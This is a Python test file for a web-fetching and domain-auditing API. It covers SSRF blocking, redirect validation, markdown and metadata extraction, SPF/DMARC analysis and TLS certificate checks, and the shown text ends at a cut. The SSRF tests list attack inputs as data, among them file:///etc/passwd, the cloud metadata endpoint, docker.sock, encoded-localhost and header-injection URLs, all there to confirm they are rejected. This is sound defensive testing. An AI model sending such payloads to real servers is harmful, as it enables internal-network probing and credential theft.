def test_valid_production_settings_and_backend_factory(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    lnbits_settings = make_prod_settings(tmp_path)
    backend = create_lightning_backend(lnbits_settings)
    assert isinstance(backend, LnbitsBackend)
    assert backend.provider_name == "lnbits"

    demo = create_lightning_backend(make_settings(tmp_path))
    assert isinstance(demo, DemoBackend)

    nwc_url = "nostr+walletconnect://" + "a" * 64 + "?relay=wss%3A%2F%2Frelay.example&secret=" + "b" * 64
    nwc_settings = make_prod_settings(
        tmp_path,
        lightning_provider="alby_nwc",
        alby_nwc_url=SecretStr(nwc_url),
        nwc_timeout_seconds=7.5,
        lnbits_url="",
        lnbits_invoice_key=SecretStr(""),
    )
    seen_kwargs: dict[str, Any] = {}

    def fake_nwc(url: str, **kwargs: Any) -> tuple[str, str]:
        seen_kwargs.update(kwargs)
        return ("nwc-backend", url)

    monkeypatch.setattr(lightning_module, "AlbyNwcBackend", fake_nwc)
    assert create_lightning_backend(nwc_settings) == ("nwc-backend", nwc_url)
    assert seen_kwargs == {"timeout_seconds": 7.5, "max_concurrent_invoices": 2, "alert_callback": None}


# ---------------------------------------------------------------------------
# SSRF protection and safe fetching
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    "ip",
    [
        "127.0.0.1",
        "127.255.255.254",
        "10.0.0.1",
        "10.255.255.255",
        "172.16.0.1",
        "172.31.255.255",
        "192.168.0.1",
        "192.168.255.255",
        "169.254.169.254",
        "100.64.0.1",
        "0.0.0.0",
        "224.0.0.1",
        "255.255.255.255",
        "::1",
        "::",
        "fc00::1",
        "fd12:3456::1",
        "fe80::1",
        "ff02::1",
        "::ffff:127.0.0.1",
        "::ffff:10.0.0.5",
        "2002:7f00:1::1",
        "not-an-ip",
    ],
)
def test_is_ip_blocked_blocks_internal_and_reserved_addresses(ip: str) -> None:
    assert is_ip_blocked(ip) is True


@pytest.mark.parametrize("ip", ["93.184.216.34", "1.1.1.1", "8.8.8.8", "2606:4700:4700::1111"])
def test_is_ip_blocked_allows_public_addresses(ip: str) -> None:
    assert is_ip_blocked(ip) is False


@pytest.mark.parametrize(
    ("url", "expected_error"),
    [
        ("file:///etc/passwd", InvalidURLError),
        ("ftp://example.com/file", InvalidURLError),
        ("gopher://example.com/", InvalidURLError),
        ("javascript:alert(1)", InvalidURLError),
        ("http://localhost/", SSRFBlockedError),
        ("http://LOCALHOST./", SSRFBlockedError),
        ("http://127.0.0.1/", SSRFBlockedError),
        ("http://127.1/", SSRFBlockedError),
        (f"http://{0x7F000001}/", SSRFBlockedError),  # decimal form of 127.0.0.1
        ("http://[::1]/", SSRFBlockedError),
        ("http://[::ffff:127.0.0.1]/", SSRFBlockedError),
        ("http://10.0.0.5/", SSRFBlockedError),
        ("http://172.16.0.1/", SSRFBlockedError),
        ("http://172.31.255.255/", SSRFBlockedError),
        ("http://192.168.1.10/", SSRFBlockedError),
        ("http://169.254.169.254/latest/meta-data/", SSRFBlockedError),
        ("http://100.64.0.1/", SSRFBlockedError),
        ("http://0.0.0.0/", SSRFBlockedError),
        ("http://[fc00::1]/", SSRFBlockedError),
        ("http://[fe80::1]/", SSRFBlockedError),
        ("http://example.com:8080/", SSRFBlockedError),
        ("https://example.com:80/", SSRFBlockedError),
        ("https://user:pass@example.com/", InvalidURLError),
        ("http://foo.local/", SSRFBlockedError),
        ("http://db.internal/", SSRFBlockedError),
        ("http://printer.lan/", SSRFBlockedError),
        ("http://intranet/", SSRFBlockedError),
        ("http://example.com\\@127.0.0.1/", InvalidURLError),
        ("https://example.com/path with space", InvalidURLError),
        ("https://example.com/\nheader", InvalidURLError),
        ("https://example.com/" + "a" * 2100, InvalidURLError),
    ],
)
def test_parse_and_validate_url_rejects_unsafe_targets(url: str, expected_error: type[Exception]) -> None:
    with pytest.raises(expected_error):
        parse_and_validate_url(url)


def test_parse_and_validate_url_normalizes_public_targets() -> None:
    target = parse_and_validate_url("HTTPS://Example.COM:443/pad?x=1#fragment")
    assert target.scheme == "https"
    assert target.host == "example.com"
    assert target.port == 443
    assert target.normalized == "https://example.com/pad?x=1"
    target_http = parse_and_validate_url("http://example.com")
    assert target_http.port == 80
    assert target_http.normalized == "http://example.com/"
    assert parse_and_validate_url("https://93.184.216.34/").host == "93.184.216.34"
    assert parse_and_validate_url("https://[2606:4700:4700::1111]/").normalized == "https://[2606:4700:4700::1111]/"


async def test_safe_resolver_blocks_private_mixed_and_invalid_dns_answers() -> None:
    calls: list[tuple[str, int]] = []

    def public(host: str, port: int) -> list[str]:
        calls.append((host, port))
        return ["93.184.216.34", "2606:2800:220:1:248:1893:25c8:1946", "93.184.216.34"]

    resolver = SafeResolver(resolve_fn=public)
    assert await resolver.resolve_public_ips("example.com", 443) == ["93.184.216.34", "2606:2800:220:1:248:1893:25c8:1946"]
    assert calls == [("example.com", 443)]

    private_resolver = SafeResolver(resolve_fn=lambda host, port: ["10.0.0.8"])
    with pytest.raises(SSRFBlockedError):
        await private_resolver.resolve_public_ips("rebind.example", 443)

    mixed_resolver = SafeResolver(resolve_fn=lambda host, port: ["93.184.216.34", "192.168.1.1"])
    with pytest.raises(SSRFBlockedError):
        await mixed_resolver.resolve_public_ips("mixed.example", 443)

    with pytest.raises(SSRFBlockedError):
        await SafeResolver(resolve_fn=lambda host, port: ["not-an-ip"]).resolve_public_ips("bad.example", 443)

    with pytest.raises(HostResolutionError):
        await SafeResolver(resolve_fn=lambda host, port: []).resolve_public_ips("empty.example", 443)

    def failing(host: str, port: int) -> list[str]:
        raise socket.gaierror("NXDOMAIN")

    with pytest.raises(HostResolutionError):
        await SafeResolver(resolve_fn=failing).resolve_public_ips("missing.example", 443)

    never_called: list[str] = []

    def should_not_be_called(host: str, port: int) -> list[str]:
        never_called.append(host)
        return ["93.184.216.34"]

    with pytest.raises(SSRFBlockedError):
        await SafeResolver(resolve_fn=should_not_be_called).resolve_public_ips("service.local", 443)
    assert never_called == []

    literal_resolver = SafeResolver(resolve_fn=should_not_be_called)
    assert await literal_resolver.resolve_public_ips("93.184.216.34", 443) == ["93.184.216.34"]
    with pytest.raises(SSRFBlockedError):
        await literal_resolver.resolve_public_ips("127.0.0.1", 80)
    assert never_called == []


async def test_pinned_backend_connects_to_validated_ip_not_hostname() -> None:
    class FakeInnerBackend:
        def __init__(self) -> None:
            self.calls: list[dict[str, Any]] = []

        async def connect_tcp(self, host: str, port: int, timeout: float | None = None, local_address: str | None = None, socket_options: Any = None) -> str:
            self.calls.append({"host": host, "port": port, "timeout": timeout})
            return "stream"

        async def connect_unix_socket(self, path: str, timeout: float | None = None, socket_options: Any = None) -> str:
            return "unix"

        async def sleep(self, seconds: float) -> None:
            return None

    inner = FakeInnerBackend()
    resolver = SafeResolver(resolve_fn=lambda host, port: ["93.184.216.34"])
    backend = PinnedNetworkBackend(resolver, inner=inner)  # type: ignore[arg-type]
    stream = await backend.connect_tcp("example.com", 443, timeout=5.0)
    assert stream == "stream"
    assert inner.calls == [{"host": "93.184.216.34", "port": 443, "timeout": 5.0}]

    evil_inner = FakeInnerBackend()
    evil_backend = PinnedNetworkBackend(SafeResolver(resolve_fn=lambda host, port: ["127.0.0.1"]), inner=evil_inner)  # type: ignore[arg-type]
    with pytest.raises(SSRFBlockedError):
        await evil_backend.connect_tcp("evil.example", 443)
    assert evil_inner.calls == []

    with pytest.raises(SSRFBlockedError):
        await backend.connect_unix_socket("/var/run/docker.sock")


async def test_safe_fetcher_validates_every_redirect_and_follows_public_redirects(monkeypatch: pytest.MonkeyPatch) -> None:
    def resolver_fn(host: str, port: int) -> list[str]:
        return {
            "public.example": ["93.184.216.34"],
            "other.example": ["93.184.216.35"],
            "internal.example": ["10.0.0.7"],
        }[host]

    resolver = SafeResolver(resolve_fn=resolver_fn)
    fetcher = SafeFetcher(resolver=resolver, max_redirects=2)
    calls: list[str] = []

    async def fake_fetch_once(target: Any) -> RawResponse:
        calls.append(target.normalized)
        if len(calls) == 1:
            return RawResponse(302, {"location": "http://internal.example/secret"}, b"")
        return RawResponse(200, {"content-type": "text/html; charset=utf-8"}, b"<html><body>ok</body></html>")

    monkeypatch.setattr(fetcher, "_fetch_once", fake_fetch_once)
    try:
        with pytest.raises(SSRFBlockedError):
            await fetcher.fetch("https://public.example/start")
        assert calls == ["https://public.example/start"]

        calls.clear()

        async def public_redirect(target: Any) -> RawResponse:
            calls.append(target.normalized)
            if len(calls) == 1:
                return RawResponse(301, {"location": "https://other.example/final"}, b"")
            return RawResponse(200, {"content-type": "text/html"}, "<html><body>caf\u00e9</body></html>".encode("utf-8"))

        monkeypatch.setattr(fetcher, "_fetch_once", public_redirect)
        page = await fetcher.fetch("https://public.example/start")
        assert page.requested_url == "https://public.example/start"
        assert page.url == "https://other.example/final"
        assert page.status_code == 200
        assert "caf\u00e9" in page.text
        assert calls == ["https://public.example/start", "https://other.example/final"]

        calls.clear()

        async def loop_redirect(target: Any) -> RawResponse:
            calls.append(target.normalized)
            return RawResponse(302, {"location": "https://other.example/again"}, b"")

        monkeypatch.setattr(fetcher, "_fetch_once", loop_redirect)
        with pytest.raises(TooManyRedirectsError):
            await fetcher.fetch("https://public.example/start")
        assert len(calls) == 3  # max_redirects=2 -> three responses

        async def pdf_response(target: Any) -> RawResponse:
            return RawResponse(200, {"content-type": "application/pdf"}, b"%PDF-1.4")

        monkeypatch.setattr(fetcher, "_fetch_once", pdf_response)
        with pytest.raises(UnsupportedContentTypeError):
            await fetcher.fetch("https://public.example/file.pdf")

        async def not_found(target: Any) -> RawResponse:
            return RawResponse(404, {"content-type": "text/html"}, b"missing")

        monkeypatch.setattr(fetcher, "_fetch_once", not_found)
        with pytest.raises(FetchError) as exc_info:
            await fetcher.fetch("https://public.example/missing")
        assert exc_info.value.details.get("upstream_status") == 404

        async def redirect_to_file(target: Any) -> RawResponse:
            return RawResponse(302, {"location": "file:///etc/passwd"}, b"")

        monkeypatch.setattr(fetcher, "_fetch_once", redirect_to_file)
        with pytest.raises(InvalidURLError):
            await fetcher.fetch("https://public.example/start")
    finally:
        await fetcher.close()


def test_decompression_and_html_decoding_are_bounded() -> None:
    payload = b"<html>hello gzip</html>"
    assert _decompress_body(gzip.compress(payload), "gzip", 1000) == payload
    assert _decompress_body(zlib.compress(payload), "deflate", 1000) == payload
    raw_deflate = zlib.compressobj(wbits=-zlib.MAX_WBITS)
    deflated = raw_deflate.compress(payload) + raw_deflate.flush()
    assert _decompress_body(deflated, "deflate", 1000) == payload
    with pytest.raises(UpstreamTooLargeError):
        _decompress_body(gzip.compress(b"x" * 5000), "gzip", 1000)
    with pytest.raises(FetchError):
        _decompress_body(payload, "br", 1000)
    with pytest.raises(FetchError):
        _decompress_body(b"not-gzip", "gzip", 1000)

    assert _decode_html(b"<p>caf\xe9</p>", "text/html; charset=iso-8859-1") == "<p>caf\u00e9</p>"
    assert _decode_html(b'<meta charset="windows-1252"><p>caf\xe9</p>', "text/html") == '<meta charset="windows-1252"><p>caf\u00e9</p>'
    assert _decode_html(b"\xef\xbb\xbf<p>ok</p>", "text/html") == "<p>ok</p>"
    assert _decode_html(b"<p>caf\xc3\xa9</p>", "text/html") == "<p>caf\u00e9</p>"


# ---------------------------------------------------------------------------
# Markdown and metadata extraction
# ---------------------------------------------------------------------------


def test_extract_clean_markdown_strips_ads_menus_scripts_and_boilerplate() -> None:
    result = extract_clean_markdown(SAMPLE_ARTICLE_HTML, "https://example.com/article")
    markdown = result["markdown"]
    assert isinstance(markdown, str)
    assert result["title"] == "Paginatitel - Voorbeeldsite"
    assert "# Grote kop" in markdown
    assert "## Subkop" in markdown
    assert "**belangrijke**" in markdown
    assert "[link naar meer](https://example.org/meer)" in markdown
    assert "- Eerste punt" in markdown and "- Tweede punt" in markdown
    for unwanted in ("Home", "Over ons", "cookies", "Accepteer alles", "KOOP NU", "advertentie", "Copyright", "console.log", "tracker", "Gerelateerde artikelen"):
        assert unwanted not in markdown
    assert result["word_count"] == count_words(markdown)
    assert result["word_count"] > 30


def test_clean_markdown_falls_back_to_markdownify_when_trafilatura_returns_none(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(markdown_module.trafilatura, "extract", lambda *args, **kwargs: None)
    result = extract_clean_markdown(SAMPLE_ARTICLE_HTML, "https://example.com/article")
    markdown = result["markdown"]
    assert "# Grote kop" in markdown
    assert "**belangrijke**" in markdown
    assert "[link naar meer](https://example.org/meer)" in markdown
    for unwanted in ("Home", "cookies", "KOOP NU", "Copyright", "console.log", "Gerelateerde artikelen"):
        assert unwanted not in markdown
    assert result["title"] == "Paginatitel - Voorbeeldsite"


def test_extract_clean_markdown_rejects_empty_pages() -> None:
    with pytest.raises(ContentExtractionError):
        extract_clean_markdown("", "https://example.com/empty")
    with pytest.raises(ContentExtractionError):
        extract_clean_markdown("<html><head><title>Leeg</title></head><body><script>var x=1;</script></body></html>", "https://example.com/empty")


def test_count_words_ignores_link_targets_and_urls() -> None:
    assert count_words("Hello [world](https://example.com/long/path) **again**") == 3
    assert count_words("https://example.com/a/b/c") == 0
    assert count_words("Een state-of-the-art systeem.") == 3


def test_extract_metadata_returns_open_graph_jsonld_canonical_language_and_external_links() -> None:
    result = extract_metadata(METADATA_HTML, "https://example.com/articles/1")
    assert result["title"] == "Meta Titel"
    assert result["language"] == "nl-BE"
    assert result["canonical_url"] == "https://example.com/canonical-page"
    assert result["open_graph"] == {
        "og:title": "OG Titel",
        "og:image": ["https://cdn.example.com/a.jpg", "https://cdn.example.com/b.jpg"],
        "og:description": "Een beschrijving",
        "article:published_time": "2026-01-02T03:04:05Z",
    }
    assert len(result["json_ld"]) == 3
    assert result["json_ld"][0]["@type"] == "Article"
    assert [item["@type"] for item in result["json_ld"][1:]] == ["Organization", "WebSite"]
    urls = [link["url"] for link in result["external_links"]]
    assert urls == [
        "https://other.org/path?x=1#frag",
        "https://cdn.other.net/lib.js",
        "https://other.org/path?x=1#frag",
    ]
    assert result["external_links"][0]["text"] == "Externe link"
    assert result["external_links"][1]["rel"] == "nofollow noopener"


def test_extract_metadata_fallbacks() -> None:
    html = """<html><head>
      <meta http-equiv="content-language" content="nl">
      <script type="application/ld+json">{ongeldig</script>
    </head><body><h1>Alleen Kop</h1><a href="/binnen">Binnen</a><a href="mailto:x@y.z">Mail</a></body></html>"""
    result = extract_metadata(html, "https://example.com/page")
    assert result["title"] == "Alleen Kop"
    assert result["language"] == "nl"
    assert result["canonical_url"] is None
    assert result["json_ld"] == []
    assert result["open_graph"] == {}
    assert result["external_links"] == []

    locale_html = '<html><head><meta property="og:locale" content="nl_NL"><meta property="og:title" content="OG Only"></head><body></body></html>'
    locale_result = extract_metadata(locale_html, "https://example.com/")
    assert locale_result["language"] == "nl_NL"
    assert locale_result["title"] == "OG Only"


# ---------------------------------------------------------------------------
# DNS and TLS/SSL auditing
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    ("raw", "expected_display", "expected_ascii"),
    [
        ("example.com", "example.com", "example.com"),
        ("  Example.COM. ", "example.com", "example.com"),
        ("b\u00fccher.example", "b\u00fccher.example", "xn--bcher-kva.example"),
    ],
)
def test_validate_domain_accepts_public_domains(raw: str, expected_display: str, expected_ascii: str) -> None:
    assert validate_domain(raw) == (expected_display, expected_ascii)


@pytest.mark.parametrize(
    "raw",
    [
        "",
        "   ",
        "example",
        "https://example.com",
        "example.com/path",
        "user@example.com",
        "example.com:443",
        "127.0.0.1",
        "1.1.1.1",
        "::1",
        "a..b.com",
        "-bad.example.com",
        "bad-.example.com",
        "bad_label.example.com",
        "exa mple.com",
    ],
)
def test_validate_domain_rejects_invalid_input(raw: str) -> None:
    with pytest.raises(InvalidDomainError):
        validate_domain(raw)


@pytest.mark.parametrize("raw", ["localhost", "foo.local", "db.internal", "printer.lan", "x.home.arpa"])
def test_validate_domain_blocks_internal_domains(raw: str) -> None:
    with pytest.raises(SSRFBlockedError):
        validate_domain(raw)


def test_analyze_spf_handles_valid_missing_multiple_permissive_and_lookup_limits() -> None:
    valid = analyze_spf(["google-site-verification=abc", "v=spf1 include:_spf.example.com ip4:192.0.2.1 -all"])
    assert valid["found"] is True and valid["valid"] is True
    assert valid["all"] == "-all"
    assert valid["dns_lookups_estimated"] == 1
    assert valid["issues"] == []

    missing = analyze_spf(["v=other"])
    assert missing["found"] is False and missing["valid"] is False
    assert missing["issues"] == ["missing_spf_record"]

    multiple = analyze_spf(["v=spf1 -all", "v=spf1 ~all"])
    assert multiple["valid"] is False and "multiple_spf_records" in multiple["issues"]

    permissive = analyze_spf(["v=spf1 +all"])
    assert permissive["valid"] is False and "permissive_all_mechanism" in permissive["issues"]

    neutral = analyze_spf(["v=spf1 ?all"])
    assert neutral["valid"] is True and "neutral_all_mechanism" in neutral["issues"]

    no_all = analyze_spf(["v=spf1 ip4:192.0.2.1"])
    assert "missing_all_mechanism" in no_all["issues"]

    too_many = analyze_spf(["v=spf1 " + " ".join(f"include:spf{i}.example.com" for i in range(11)) + " -all"])
    assert too_many["valid"] is False and "too_many_dns_lookups" in too_many["issues"]
    assert too_many["dns_lookups_estimated"] == 11


def test_analyze_dmarc_handles_valid_missing_multiple_and_invalid_tags() -> None:
    valid = analyze_dmarc(["v=DMARC1; p=reject; sp=quarantine; pct=50; rua=mailto:a@example.com,mailto:b@example.com; ruf=mailto:f@example.com; adkim=s; aspf=s"])
    assert valid["found"] is True and valid["valid"] is True
    assert valid["policy"] == "reject"
    assert valid["subdomain_policy"] == "quarantine"
    assert valid["percentage"] == 50
    assert valid["rua"] == ["mailto:a@example.com", "mailto:b@example.com"]
    assert valid["ruf"] == ["mailto:f@example.com"]
    assert valid["alignment"] == {"dkim": "s", "spf": "s"}

    defaults = analyze_dmarc(["v=DMARC1; p=none"])
    assert defaults["valid"] is True and defaults["percentage"] == 100
    assert defaults["alignment"] == {"dkim": "r", "spf": "r"}
    assert defaults["issues"] == []

    missing = analyze_dmarc(["v=spf1 -all"])
    assert missing["found"] is False and missing["issues"] == ["missing_dmarc_record"]

    multiple = analyze_dmarc(["v=DMARC1; p=reject", "v=DMARC1; p=none"])
    assert multiple["valid"] is False and "multiple_dmarc_records" in multiple["issues"]

    invalid = analyze_dmarc(["v=DMARC1; p=alles; pct=150; adkim=x; kapot"])
    assert invalid["valid"] is False
    assert invalid["percentage"] is None
    assert {"missing_or_invalid_policy", "invalid_pct", "invalid_alignment", "malformed_tag"}.issubset(set(invalid["issues"]))


class FakeDnsClient:
    def __init__(self, mapping: dict[tuple[str, str], DnsQueryResult]) -> None:
        self.mapping = mapping
        self.calls: list[tuple[str, str]] = []

    async def query(self, name: str, rdtype: str) -> DnsQueryResult:
        self.calls.append((name, rdtype))
        return copy.deepcopy(self.mapping.get((name, rdtype), DnsQueryResult([], "no_records", None)))


def _dns_mapping_for_example() -> dict[tuple[str, str], DnsQueryResult]:
    return {
        ("example.com", "A"): DnsQueryResult(["93.184.216.34"], "ok"),
        ("example.com", "AAAA"): DnsQueryResult(["2606:2800:220:1:248:1893:25c8:1946"], "ok"),
        ("example.com", "MX"): DnsQueryResult(["20 mail2.example.com.", "10 mail.example.com."], "ok"),
        ("example.com", "TXT"): DnsQueryResult(["google-site-verification=abc", "v=spf1 include:_spf.example.com -all"], "ok"),
        ("_dmarc.example.com", "TXT"): DnsQueryResult(["v=DMARC1; p=reject; rua=mailto:dmarc@example.com"], "ok"),
    }


async def test_dns_ssl_auditor_full_report_with_valid_data() -> None:
    dns = FakeDnsClient(_dns_mapping_for_example())

    async def tls_probe(domain: str) -> dict[str, Any]:
        assert domain == "example.com"
        return make_tls_dict()

    auditor = DnsSslAuditor(dns_client=dns, tls_probe=tls_probe)
    report = await auditor.audit("Example.COM.")

    assert report["domain"] == "example.com"
    assert report["ascii_domain"] == "example.com"
    assert report["dns"]["A"]["records"] == ["93.184.216.34"]
    assert report["dns"]["AAAA"]["records"] == ["2606:2800:220:1:248:1893:25c8:1946"]
    assert report["dns"]["MX"]["records"] == [
        {"priority": 10, "exchange": "mail.example.com"},
        {"priority": 20, "exchange": "mail2.example.com"},
    ]
    assert report["dns"]["SPF"]["valid"] is True
    assert report["dns"]["SPF"]["all"] == "-all"
    assert report["dns"]["SPF"]["dns_lookups_estimated"] == 1
    assert report["dns"]["DMARC"]["valid"] is True
    assert report["dns"]["DMARC"]["policy"] == "reject"
    assert report["dns"]["DMARC"]["query_name"] == "_dmarc.example.com"
    assert report["dns"]["DMARC"]["rua"] == ["mailto:dmarc@example.com"]
    assert report["tls"]["valid"] is True
    assert report["findings"] == []
    assert report["findings_summary"] == {"critical": 0, "high": 0, "medium": 0, "low": 0, "info": 0}
    assert report["score"] == 100
    DnsSslReport.model_validate(report)

    queried = {(name, rdtype) for name, rdtype in dns.calls}
    assert queried == {
        ("example.com", "A"),
        ("example.com", "AAAA"),
        ("example.com", "MX"),
        ("example.com", "TXT"),
        ("_dmarc.example.com", "TXT"),
    }


async def test_dns_ssl_auditor_reports_findings_and_lowers_score() -> None:
    dns = FakeDnsClient(
        {
            ("broken.example", "A"): DnsQueryResult([], "nxdomain"),
            ("broken.example", "AAAA"): DnsQueryResult([], "nxdomain"),
            ("broken.example", "MX"): DnsQueryResult([], "nxdomain"),
            ("broken.example", "TXT"): DnsQueryResult([], "nxdomain"),
            ("_dmarc.broken.example", "TXT"): DnsQueryResult([], "nxdomain"),
        }
    )

    async def tls_probe(domain: str) -> dict[str, Any]:
        return make_tls_dict(
            hostname=domain,
            valid=False,
            trusted_chain=False,
            hostname_matches=False,
            expired=True,
            days_remaining=-10,
            error="certificate chain is not trusted (self-signed certificate); certificate does not match hostname broken.example; certificate has expired.",
        )

    auditor = DnsSslAuditor(dns_client=dns, tls_probe=tls_probe)
    report = await auditor.audit("broken.example")
    codes = {finding["code"] for finding in report["findings"]}
    assert {"no_dns_addresses", "spf_missing", "dmarc_missing", "tls_certificate_expired", "tls_hostname_mismatch", "tls_untrusted_chain"}.issubset(codes)
    assert report["score"] == 0
    assert report["findings_summary"]["critical"] >= 2
    DnsSslReport.model_validate(report)


async def test_dns_ssl_auditor_flags_expiring_certificate_and_reports_dns_errors() -> None:
    dns = FakeDnsClient(
        {
            ("soon.example", "A"): DnsQueryResult(["93.184.216.34"], "ok"),
            ("soon.example", "AAAA"): DnsQueryResult([], "error", "DNS query failed (Timeout)."),
            ("soon.example", "MX"): DnsQueryResult([], "no_records"),
            ("soon.example", "TXT"): DnsQueryResult(["v=spf1 +all"], "ok"),
            ("_dmarc.soon.example", "TXT"): DnsQueryResult(["v=DMARC1; p=none; pct=25"], "ok"),
        }
    )

    async def tls_probe(domain: str) -> dict[str, Any]:
        return make_tls_dict(hostname=domain, days_remaining=10, validity_days=90)

    auditor = DnsSslAuditor(dns_client=dns, tls_probe=tls_probe)
    report = await auditor.audit("soon.example")
    codes = {finding["code"] for finding in report["findings"]}
    assert {"dns_aaaa_lookup_failed", "spf_permissive_all", "dmarc_policy_none", "dmarc_partial_enforcement", "tls_certificate_expiring_soon"}.issubset(codes)
    assert 0 < report["score"] < 100


async def test_probe_tls_blocks_private_resolution_and_reports_unresolvable_domains() -> None:
    private_resolver = SafeResolver(resolve_fn=lambda host, port: ["127.0.0.1"])
    with pytest.raises(SSRFBlockedError):
        await probe_tls("example.com", resolver=private_resolver, timeout=2.0)

    empty_resolver = SafeResolver(resolve_fn=lambda host, port: [])
    result = await probe_tls("example.com", resolver=empty_resolver, timeout=2.0)
    assert result["checked"] is False
    assert result["valid"] is False
    assert result["error"] == "Could not resolve the domain to a public IP address."

    async def raising_probe(domain: str) -> dict[str, Any]:
        raise SSRFBlockedError("private target")

    auditor = DnsSslAuditor(dns_client=FakeDnsClient(_dns_mapping_for_example()), tls_probe=raising_probe)
    with pytest.raises(SSRFBlockedError):
        await auditor.audit("example.com")


def test_hostname_matching_rules() -> None:
    assert hostname_matches("example.com", "example.com") is True
    assert hostname_matches("EXAMPLE.COM.", "example.com") is True
    assert hostname_matches("*.example.com", "www.example.com") is True
    assert hostname_matches("*.example.com", "a.b.example.com") is False
    assert hostname_matches("*.example.com", "example.com") is False
    assert hostname_matches("*.example.com", "badexample.com") is False
    assert hostname_matches("www.example.com", "example.com") is False
    assert hostname_matches("", "example.com") is False


def _make_certificate_files(
    tmp_path: Path,
    *,
    common_name: str,
    issuer_org: str,
    sans: list[str],
    not_before: datetime,
    not_after: datetime,
) -> tuple[x509.Certificate, Path, Path]:
    key = ec.generate_private_key(ec.SECP256R1())
    subject = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, common_name)])
    issuer = x509.Name(
        [
            x509.NameAttribute(NameOID.ORGANIZATION_NAME, issuer_org),
            x509.NameAttribute(NameOID.COMMON_NAME, "Test CA"),
        ]
    )
    certificate = (
        x509.CertificateBuilder()
        .subject_name(subject)
        .issuer_name(issuer)
        .public_key(key.public_key())
        .serial_number(x509.random_serial_number())
        .not_valid_before(not_before)
        .not_valid_after(not_after)
        .add_extension(x509.SubjectAlternativeName([x509.DNSName(name) for name in sans]), critical=False)
        .add_extension(x509.BasicConstraints(ca=False, path_length=None), critical=True)
        .sign(key, hashes.SHA256())
    )
    cert_path = tmp_path / f"{common_name}.crt.pem"
    key_path = tmp_path / f"{common_name}.key.pem"
    cert_path.write_bytes(certificate.public_bytes(serialization.Encoding.PEM))
    key_path.write_bytes(
        key.private_bytes(
            serialization.Encoding.PEM,
            serialization.PrivateFormat.PKCS8,
            serialization.NoEncryption(),
        )
    )
    return certificate, cert_path, key_path


def test_analyze_certificate_fields_expiry_and_hostname(tmp_path: Path) -> None:
    fixed_now = datetime(2026, 12, 19, 12, 0, 0, tzinfo=timezone.utc)
    certificate, _, _ = _make_certificate_files(
        tmp_path,
        common_name="example.com",
        issuer_org="Test Issuer",
        sans=["example.com", "*.example.com"],
        not_before=fixed_now - timedelta(days=10),
        not_after=fixed_now + timedelta(days=90),
    )
    der = certificate.public_bytes(serialization.Encoding.DER)
    info = analyze_certificate(der, "api.example.com", now=fixed_now)
    assert info["issuer"] == "Test Issuer"
    assert info["issuer_dn"]["common_name"] == "Test CA"
    assert info["issuer_dn"]["organization"] == "Test Issuer"
    assert info["subject"] == {"common_name": "example.com"}
    assert info["subject_alt_names"] == ["example.com", "*.example.com"]
    assert info["hostname_matches"] is True
    assert info["expired"] is False
    assert info["not_yet_valid"] is False
    assert info["days_remaining"] == 90
    assert info["validity_days"] == 100
    assert info["certificate_valid"] is True
    assert info["valid_to"] == "2027-03-19T12:00:00Z"

    mismatch = analyze_certificate(der, "other.test", now=fixed_now)
    assert mismatch["hostname_matches"] is False
    assert mismatch["certificate_valid"] is False

    expired_cert, _, _ = _make_certificate_files(
        tmp_path,
        common_name="expired.example",
        issuer_org="Test Issuer",
        sans=["expired.example"],
        not_before=fixed_now - timedelta(days=100),
        not_after=fixed_now - timedelta(days=1),
    )
    expired = analyze_certificate(expired_cert.public_bytes(serialization.Encoding.DER), "expired.example", now=fixed_now)
    assert expired["expired"] is True
    assert expired["days_remaining"] == -1
    assert expired["certificate_valid"] is False

    future_cert, _, _ = _make_certificate_files(
        tmp_path,
        common_name="future.example",
        issuer_org="Test Issuer",
        sans=["future.example"],
        not_before=fixed_now + timedelta(days=1),
        not_after=fixed_now + timedelta(days=30),
    )
    future = analyze_certificate(future_cert.public_bytes(serialization.Encoding.DER), "future.example", now=fixed_now)
    assert future["not_yet_valid"] is True
    assert future["certificate_valid"] is False


async def test_inspect_tls_endpoint_against_local_self_signed_server(tmp_path: Path) -> None:
    fixed_now = datetime.now(timezone.utc).replace(microsecond=0)
    _, cert_path, key_path = _make_certificate_files(
        tmp_path,
        common_name="localhost",
        issuer_org="Test Issuer",
        sans=["localhost"],
        not_before=fixed_now - timedelta(days=2),
        not_after=fixed_now + timedelta(days=30),
    )
    server_context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    server_context.load_cert_chain(certfile=str(cert_path), keyfile=str(key_path))

    async def handle_client(reader: asyncio.StreamReader, writer: asyncio.StreamWriter) -> None:
        try:
            await asyncio.sleep(0.05)
        finally:
            writer.close()
            try:
                await writer.wait_closed()
            except Exception:
                pass

    server = await asyncio.start_server(handle_client, "127.0.0.1", 0, ssl=server_context)
    port = server.sockets[0].getsockname()[1]
    try:
        result = await _inspect_tls_endpoint("127.0.0.1", "localhost", port=port, timeout=3.0, now=fixed_now)
    finally:
        server.close()
        await server.wait_closed()

    assert result["checked"] is True
    assert result["ip"] == "127.0.0.1"
    assert result["port"] == port
    assert result["issuer"] == "Test Issuer"
    assert result["hostname_matches"] is True
    assert result["subject_alt_names"] == ["localhost"]
    assert result["trusted_chain"] is False
    assert result["valid"] is False
    assert result["tls_version"] in ("TLSv1.2", "TLSv1.3")
    assert result["cipher"]
    assert result["days_remaining"] in (29, 30)
    assert result["error"] and "not trusted" in result["error"]


# ---------------------------------------------------------------------------
# L402 service, revenue tracker and API flows
# ---------------------------------------------------------------------------


def test_discovery_documents_describe_endpoints_prices_and_l402(tmp_path: Path) -> None:
    settings = make_settings(tmp_path)
    fetcher = FakeFetcher()
    auditor = FakeAuditor()
    app = make_app(settings, fetcher=fetcher, auditor=auditor)
    with TestClient(app) as client:
        index = client.get("/")
        assert index.status_code == 200
        index_data = index.json()
        assert index_data["demo_mode"] is True
        assert {item["path"]: item["price_sats"] for item in index_data["paid_endpoints"]} == {
            "/v1/clean-markdown": 10,
            "/v1/extract-metadata": 5,
            "/v1/render-extract": 35,
            "/v1/web-search": 20,
            "/v1/dns-ssl-audit": 15,
            "/v1/pdf-to-markdown": 10,
            "/v1/site-report": 50,
            "/v1/screenshot-pdf": 50,
            "/v1/webhook-box": 20,
            "/v1/fix-lookup": 10,
            "/v1/agent-reputation": 10,
            "/v1/vault/put": 5,
            "/v1/pipeline": 75,
            "/v1/watch": 50,
